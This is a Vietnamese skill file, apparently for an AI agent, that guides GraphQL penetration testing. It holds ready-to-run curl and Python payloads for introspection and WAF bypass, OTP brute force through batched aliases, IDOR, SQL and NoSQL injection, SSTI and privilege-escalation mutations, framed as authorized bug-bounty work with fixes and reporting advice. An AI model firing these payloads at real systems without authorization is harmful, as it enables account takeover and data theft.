---
name: graphql-audit
description: "Kiểm tra GraphQL từ cấu trúc schema đến quyền từng đối tượng/trường, mutation, subscription và cách resolver xử lý đầu vào. Bao gồm introspection, gợi ý tên trường, batching/alias, giới hạn độ sâu, SQLi/NoSQLi, nhận diện engine và công cụ hỗ trợ. Áp dụng cho /graphql, /api/graphql hoặc API GraphQL qua HTTP."
---

# Kiểm tra bảo mật GraphQL

GraphQL cho client lựa chọn trường và thao tác trong truy vấn. Một endpoint có thể dẫn đến nhiều resolver và ranh giới quyền khác nhau. **Schema** là mô tả kiểu/trường/thao tác; **introspection** cho phép hỏi trực tiếp cấu trúc đó; **resolver** là phần mã xử lý dữ liệu cho trường. Hiểu schema là bước lập bản đồ, chưa tự chứng minh tác động.

## 0. Kiểm tra nhanh

Chạy bộ kiểm tra; thử introspection hoặc gợi ý trường khi bị tắt; nhận diện engine; xem batching và alias; kiểm tra IDOR, quyền từng trường, đầu vào SQL/NoSQL, subscription giữa người dùng, cách chặn __schema và giới hạn mutation. Các con số 100 truy vấn/1.000 alias trong nguồn là tình huống kiểm thử của tài liệu, cần đọc cùng phạm vi được phép.

## 1. Công cụ graphql_audit.sh

```bash
# Rà cơ bản.
bash poirot/tools/graphql_audit.sh https://target.com/graphql

# Kèm cookie xác thực.
bash poirot/tools/graphql_audit.sh https://target.com/api/graphql --cookie "session=abc123"

# Kèm header Authorization.
bash poirot/tools/graphql_audit.sh https://target.com/graphql --header "Authorization: Bearer TOKEN"

# Đi qua proxy Burp.
bash poirot/tools/graphql_audit.sh https://target.com/graphql --proxy http://127.0.0.1:8080

# Chọn thư mục đầu ra riêng.
bash poirot/tools/graphql_audit.sh https://target.com/graphql --output-dir ./findings/target/graphql
```

Đầu ra `findings/<target>/graphql/<timestamp>/` gồm introspection.json, fingerprint.txt, field_suggestions.txt, batching_dos.txt, alias_bomb.txt, injection.txt, cop_report.txt và summary.txt. Chúng lần lượt ghi schema, engine, trường tìm được, chênh lệch thời gian batching, kết quả alias, thử chèn dữ liệu, checklist graphql-cop và tóm tắt từng bước.

## 2. Xem cấu trúc bằng introspection

```bash
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ __schema { queryType { name } } }"}' | jq .
```

```bash
# Lấy schema introspection đầy đủ để xem qua InQL hoặc graphql-voyager.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{
    "query": "query IntrospectionQuery { __schema { queryType { name } mutationType { name } subscriptionType { name } types { ...FullType } directives { name description locations args { ...InputValue } } } } fragment FullType on __Type { kind name description fields(includeDeprecated: true) { name description args { ...InputValue } type { ...TypeRef } isDeprecated deprecationReason } inputFields { ...InputValue } interfaces { ...TypeRef } enumValues(includeDeprecated: true) { name description isDeprecated deprecationReason } possibleTypes { ...TypeRef } } fragment InputValue on __InputValue { name description type { ...TypeRef } defaultValue } fragment TypeRef on __Type { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } } } } }"
  }' | jq . > schema.json
```

Chú ý mutation updateUser/deleteAccount/changeEmail/changePassword; truy vấn user/order theo ID; trường internalNote/adminOnly/role/isAdmin/rawPassword/apiKey; kiểu AdminUser/InternalConfig/DebugInfo; trường deprecated và subscription. Dữ liệu đó giúp chọn đường kiểm tra quyền, không nên dừng ở việc tải được schema.

Khi __schema bị chặn, nguồn minh họa xuống dòng, fragment, __type, GET và WebSocket để kiểm tra các nhánh xử lý khác nhau:

```bash
# Biến thể newline để đối chiếu bộ lọc từ khóa đơn giản.
{"query": "query {\n  __schema\n  { queryType { name } } }"}

# Biến thể GraphQL fragment.
{"query": "fragment f on __Schema { queryType { name } } { ...f }"}

# Dùng __type thay __schema để đối chiếu phạm vi bộ lọc.
{"query": "{ __type(name: \"User\") { fields { name type { name } } } }"}

# Thử GET khi server chỉ lọc POST, nếu luồng đó được hỗ trợ.
GET /graphql?query={__schema{queryType{name}}}

# Thử kênh WebSocket của GraphQL subscription.
# Đường mã khác có thể áp kiểm introspection khác.
```

## 3. Tìm trường qua thông báo gợi ý

Lỗi “Did you mean…?” có thể tiết lộ tên trường khi gõ sai. Thử thủ công rồi dùng clairvoyance nếu phù hợp:

```bash
# Gõ sai nhẹ field đã biết để quan sát suggestion.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ usr { id } }"}' | grep -i "suggest\|did you mean\|Cannot query"
```

```bash
# Cài công cụ.
pip install clairvoyance

# Tìm field trên type đã biết.
clairvoyance -u https://target.com/graphql -o schema.json

# Kèm phiên xác thực.
clairvoyance -u https://target.com/graphql \
  -H "Authorization: Bearer TOKEN" \
  -o schema.json

# Bắt đầu từ tên type đã biết để giảm số lần dò.
clairvoyance -u https://target.com/graphql \
  --input-document schema_partial.json \
  -o schema_full.json
```

Bản gốc ước lượng có thể khôi phục khoảng 80% thông tin introspection gồm tên kiểu, trường và tham số ngay cả khi introspection bị tắt.

## 4. Nhiều thao tác trong một yêu cầu

**Batching** gửi mảng thao tác trong một POST. **Alias** đặt nhiều tên cho các lần gọi resolver trong cùng truy vấn. Nếu chỉ giới hạn theo số yêu cầu HTTP, một yêu cầu vẫn có thể tạo nhiều lần xử lý.

```bash
# Mẫu gộp 100 query trong một request, đo thay đổi thời gian trong giới hạn được phép.
python3 -c "
import json, sys
q = {'query': '{ __typename }'}
print(json.dumps([q] * 100))
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @- -w '\nTime: %{time_total}s\n'
```

```bash
# Mẫu 500 alias; số lần resolver chạy phụ thuộc engine/cache, cần đo thay vì giả định.
python3 -c "
aliases = ' '.join(f'q{i}: __typename' for i in range(500))
print('{\"query\": \"{ ' + aliases + ' }\"}')
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @-
```

Nguồn minh họa tác động qua 100 mutation đăng nhập, 1.000 phép thử OTP hoặc 100 resetPassword trong một yêu cầu, để kiểm tra giới hạn thực sự nằm ở đâu.

```bash
# Batch alias có thể ảnh hưởng giới hạn OTP; ATO cần chứng minh đủ luồng và không gây khóa người dùng thật.
python3 -c "
import json
mutations = []
for code in range(1000, 2000):
    mutations.append(f'v{code}: verifyOTP(code: \"{code}\", token: \"VICTIM_TOKEN\") {{ success }}')
query = '{ ' + ' '.join(mutations) + ' }'
print(json.dumps({'query': query}))
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @-
```

## 5. Quyền truy cập đối tượng và từng trường

Dùng phiên A yêu cầu đối tượng B, như người dùng, đơn hàng, tin nhắn, hóa đơn hoặc cuộc hẹn. Không chỉ kiểm tra được truy vấn mà phải xem dữ liệu của ai được trả về.

```bash
# Đăng nhập bằng A, đối chiếu quyền đọc dữ liệu tài khoản thử B.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -H 'Cookie: session=USER_A_COOKIE' \
  -d '{"query":"{ user(id: 2) { email phone address paymentMethods { last4 } } }"}'

# Đối chiếu các đối tượng order, message, invoice, appointment.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -H 'Cookie: session=USER_A_COOKIE' \
  -d '{"query":"{ order(id: 999) { total items { name } user { email } } }"}'
```

Ngay cả đối tượng thuộc A, các trường role/isAdmin/internalNote/rawApiKey có thể vẫn phải hạn chế. Kiểm tra mutation trên B và việc liệt kê nhiều ID bằng alias:

```bash
# Sở hữu object không tự cho phép đọc mọi field; kiểm quyền field nhạy cảm.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ me { id email role isAdmin internalNote rawApiKey } }"}'

# Thử quyền mutation đặc quyền với dữ liệu tài khoản thử khác.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"mutation { updateUser(id: 2, role: \"admin\") { success } }"}'
```

```bash
# Mẫu đọc 50 ID trong một request; giảm lượng dữ liệu tới mức cần thiết cho bằng chứng.
python3 -c "
import json
aliases = [f'u{i}: user(id: {i}) {{ id email role }}' for i in range(1, 51)]
print(json.dumps({'query': '{ ' + ' '.join(aliases) + ' }'}))
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @-
```

## 6. Tham số đi vào resolver rồi đến thao tác nhạy cảm

Các đối số id/filter/search có thể đi vào SQL hoặc NoSQL. Tìm khác biệt phản hồi, độ trễ và dữ liệu thực để xác nhận. GraphQLmap là REPL tương tác; bản gốc lưu ý công cụ từng ghi là gqlmap không phải lựa chọn upstream hợp lệ.

```bash
# Probe SQLi ở đối số search/filter.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(search: \"admin'\''--\") { id email } }"}'

# Đối chiếu SQLi blind qua độ trễ.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(id: \"1 AND SLEEP(5)--\") { email } }"}'

# GraphQLmap là REPL tương tác theo nguồn; dùng thủ công, không giả định có batch mode.
# Nguồn ghi tên gqlmap cũ tham chiếu một upstream không còn hoạt động
# và tên PyPI là placeholder bên thứ ba; cần dùng đúng upstream của công cụ.
graphqlmap -u https://target.com/graphql --method POST \
  --headers '{"Authorization":"Bearer <token>"}'
# Tại prompt GraphQLmap, dùng lệnh/truy vấn kiểm thử phù hợp để đối chiếu dữ liệu.
```

```bash
# Toán tử MongoDB đi qua ép kiểu JSON không chặt.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ login(username: {\"$gt\": \"\"}, password: {\"$gt\": \"\"}) { token } }"}'

# Biến thể thử bộ lọc regex.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(filter: {email: {\"$regex\": \".*\"}}) { id email } }"}'
```

Với bio/description được đưa vào template, kiểm tra SSTI:

```bash
# Xem field description/bio có đi vào template không an toàn không.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"mutation { updateProfile(bio: \"{{7*7}}\") { bio } }"}'
```

## 7. Các đường vượt kiểm tra quyền

So sánh truy vấn và mutation khi không có token; gọi mutation đổi role dưới tài khoản thường; và kiểm tra trường deprecated như legacyToken/adminFlags có còn áp dụng quyền đúng không.

```bash
# Đối chiếu query nhạy cảm khi không gửi token auth.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ users { id email role } }"}'

# Đối chiếu mutation khi không gửi auth.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"mutation { createAdmin(email: \"test@example.com\", password: \"pass\") { id } }"}'
```

```bash
# Bước 1: tìm mutation thay role trong schema.
# Bước 2: kiểm quyền gọi bằng tài khoản hạn chế.
curl -s -X POST https://target.com/graphql \
  -H 'Cookie: session=NORMAL_USER' \
  -d '{"query":"mutation { updateUserRole(userId: ME_ID, role: \"ADMIN\") { success } }"}'
```

```bash
# Field deprecated có thể được kiểm quyền khác; không tự kết luận bị bỏ bảo vệ.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ userProfile(id: 2) { legacyToken adminFlags } }"}'
```

## 8. Subscription và sự kiện người dùng khác

Subscription thường dùng WebSocket. Bắt một truy vấn hợp lệ rồi kiểm tra thay userId có nhận sự kiện của người khác không, hoặc có trả sự kiện mọi người do thiếu giới hạn tài khoản không. Nội dung thanh toán, tin nhắn và vị trí là các tác động được nguồn nêu.

```bash
# Đối chiếu quyền subscription sự kiện của tài khoản thử khác qua Burp hoặc wscat.
# Trước hết ghi lại query subscription hợp lệ của phiên thử.
# Sau đó thay userId sang tài khoản thử B để kiểm ranh giới quyền.

wscat -c wss://target.com/graphql \
  -s 'graphql-ws' \
  --execute '{"type":"start","id":"1","payload":{"query":"subscription { orderUpdated(userId: VICTIM_ID) { status total } }"}}'

# Xem subscription có trả sự kiện mọi user ngoài quyền không.
# Mức độ phụ thuộc dữ liệu như thanh toán, message hoặc vị trí thật được trả.
```

## 9. Độ sâu và độ phức tạp truy vấn

Kiểu vòng như User→friends→User có thể tạo truy vấn lồng sâu. Nguồn minh họa độ sâu 20 và yêu cầu đo thời gian để đánh giá chi phí xử lý khi thiếu giới hạn. Không suy ra tác động chỉ từ việc parser chấp nhận truy vấn.

```bash
# Truy vấn đệ quy theo kiểu vòng nếu schema có quan hệ tròn.
# Ví dụ User → friends → User → friends,...
python3 -c "
depth = 20
inner = 'id email'
for _ in range(depth):
    inner = f'friends {{ id {inner} }}'
print('{\"query\": \"{ me { ' + inner + ' } }\"}')
" | curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d @- -w '\nTime: %{time_total}s\n'

# Thời gian tăng tuyến tính chưa đủ chứng minh DoS; cần tác động và giới hạn tài nguyên thực tế.
```

## 10. Nhận diện engine bằng graphw00f

Engine khác nhau có đường lỗi/CVE khác nhau. Ví dụ nguồn nêu Hasura liên quan quyền/remote schema; Apollo cũ liên quan độ sâu; GraphQL-Go có CVE cũ; Graphene cần xem resolver Python; Hot Chocolate cần xem federation/SSRF; WPGraphQL cần xem quyền đối tượng.

```bash
# Không đoán pip install graphw00f vì nguồn ghi tên PyPI đó
# là placeholder bên thứ ba; đối chiếu đúng upstream rồi cài từ nguồn phù hợp.
git clone https://github.com/dolevf/graphw00f && cd graphw00f && pip install -r requirements.txt

# Nhận diện engine.
python3 -m graphw00f.main -d -t https://target.com/graphql

# Các hướng cần kiểm theo engine và phiên bản:
# Hasura: phân quyền và tích hợp remote schema.
# Apollo: giới hạn query/depth ở phiên bản cụ thể.
# GraphQL-Go: đối chiếu CVE đúng phiên bản.
# Graphene: đầu vào tới resolver Python tùy biến.
# Hot Chocolate: kiểm tích hợp federation và nguồn HTTP trong .NET.
# WPGraphQL: đối chiếu quyền object/field với role WordPress.
```

Giữ đúng cách cài từ mã nguồn trong ví dụ: bản gốc cảnh báo tên PyPI graphw00f không phải gói của công cụ này.

## 11. Checklist tự động bằng graphql-cop

```bash
# Nguồn cảnh báo tên graphql-cop trên PyPI chưa thuộc upstream ở thời điểm viết
# nên không đoán tên package; cài theo nguồn chính thức được đối chiếu.
git clone https://github.com/dolevf/graphql-cop && cd graphql-cop && pip install -r requirements.txt

# Chạy các phép kiểm của công cụ.
graphql-cop -t https://target.com/graphql

# Kèm phiên xác thực.
graphql-cop -t https://target.com/graphql \
  -H "Authorization: Bearer TOKEN"

# Các mục kiểm tra:
# Có bật introspection không.
# Có gợi ý field trong lỗi không.
# Có hỗ trợ GET không.
# Có bật query batching không.
# Giới hạn số alias.
# Giới hạn directive.
# Cho phép truy vấn lồng sâu tới đâu.
# Có giới hạn số ký tự đầu vào không.
# Introspection với mutation.
```

Công cụ kiểm tra introspection, gợi ý trường, GET, batching, alias/directive quá nhiều, đệ quy sâu, thiếu giới hạn ký tự và introspection mutation. Nguồn cảnh báo tên graphql-cop trên PyPI chưa do upstream quản lý; dùng repo được chỉ định.

## 12. Kiểm tra cách WAF hiểu GraphQL

Ví dụ đổi Content-Type, dùng GET, comment hoặc fragment để xem bộ lọc chỉ kiểm tra một dạng yêu cầu hay không:

```bash
# Đổi Content-Type để đối chiếu WAF chỉ lọc application/json.
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/graphql' \
  -d '{ __schema { queryType { name } } }'

# Introspection qua GET nếu WAF chỉ chặn POST.
curl -s "https://target.com/graphql?query=%7B__schema%7BqueryType%7Bname%7D%7D%7D"

# Comment trong query có làm bộ lọc từ khóa hiểu khác parser không.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ __sch#comment\nema { queryType { name } } }"}'

# Introspection qua fragment.
curl -s -X POST https://target.com/graphql \
  -d '{"query":"fragment s on __Schema { queryType { name } } query { ...s }"}'
```

## 13. Các chuỗi tác động

| Chuỗi trong bản gốc | Mức được nêu |
|---|---|
| Introspection → tìm mutation quản trị → gọi không xác thực | Critical. |
| Batching → thử OTP thành công → chiếm tài khoản | Critical. |
| Gợi ý trường → trường ẩn → IDOR | High. |
| Alias → vượt giới hạn → credential stuffing | High. |
| Subscription không xác thực → dữ liệu cá nhân thời gian thực | High. |
| Truy vấn sâu → thiếu giới hạn → DoS | Medium. |
| Trường deprecated → lộ dữ liệu cá nhân | Medium. |

## 14. Nội dung báo cáo

Tiêu đề nêu GraphQL, nhóm lỗi và tác động. Ghi endpoint, yêu cầu curl/HTTP nguyên dạng, phản hồi liên quan, tác động thực, các bước gửi/quan sát/xác nhận và cách sửa. Các tiêu đề mẫu trong nguồn lần lượt về lộ schema, batching dẫn đến ATO và IDOR đọc dữ liệu người khác.

Mẫu gốc liệt kê điểm ước lượng: chỉ introspection 5.3 Medium; IDOR giữa người dùng 7.5–8.5 High; batching dẫn ATO trên 9.0 Critical; mutation không xác thực 9.8 Critical. Đây là ví dụ, phải đối chiếu tác động và chính sách cụ thể trước khi gửi.

Cách sửa được nêu: giới hạn introspection ở môi trường phát triển, giới hạn độ sâu khoảng 10 hoặc theo nhu cầu, giới hạn complexity, tắt batching hoặc giới hạn từng batch, kiểm tra ownership trong mọi resolver, và không trả gợi ý trường ở production.

## Khi nào nên chuyển hướng?

Endpoint luôn 404/410; mọi truy vấn đều Unauthorized không lộ gợi ý; giới hạn kích hoạt ngay truy vấn thứ hai; chỉ đọc được __typename; hoặc chỉ là cổng Apollo Federation cần xem dịch vụ phía sau. Đây là dấu hiệu sàng lọc thời gian của tài liệu, không phải kết luận toàn hệ thống an toàn.

## Công cụ tham khảo

graphql_audit.sh của repo; graphw00f từ repo dolevf; clairvoyance qua `pipx install clairvoyance`; graphql-cop từ repo dolevf; GraphQLmap qua `pipx install git+https://github.com/swisskyrepo/GraphQLmap.git`; inql ở Burp BApp Store; graphql-voyager để xem schema; wscat qua `npm i -g wscat`. Các cách cài nguồn trong khối lệnh được giữ để tránh nhầm tên gói.
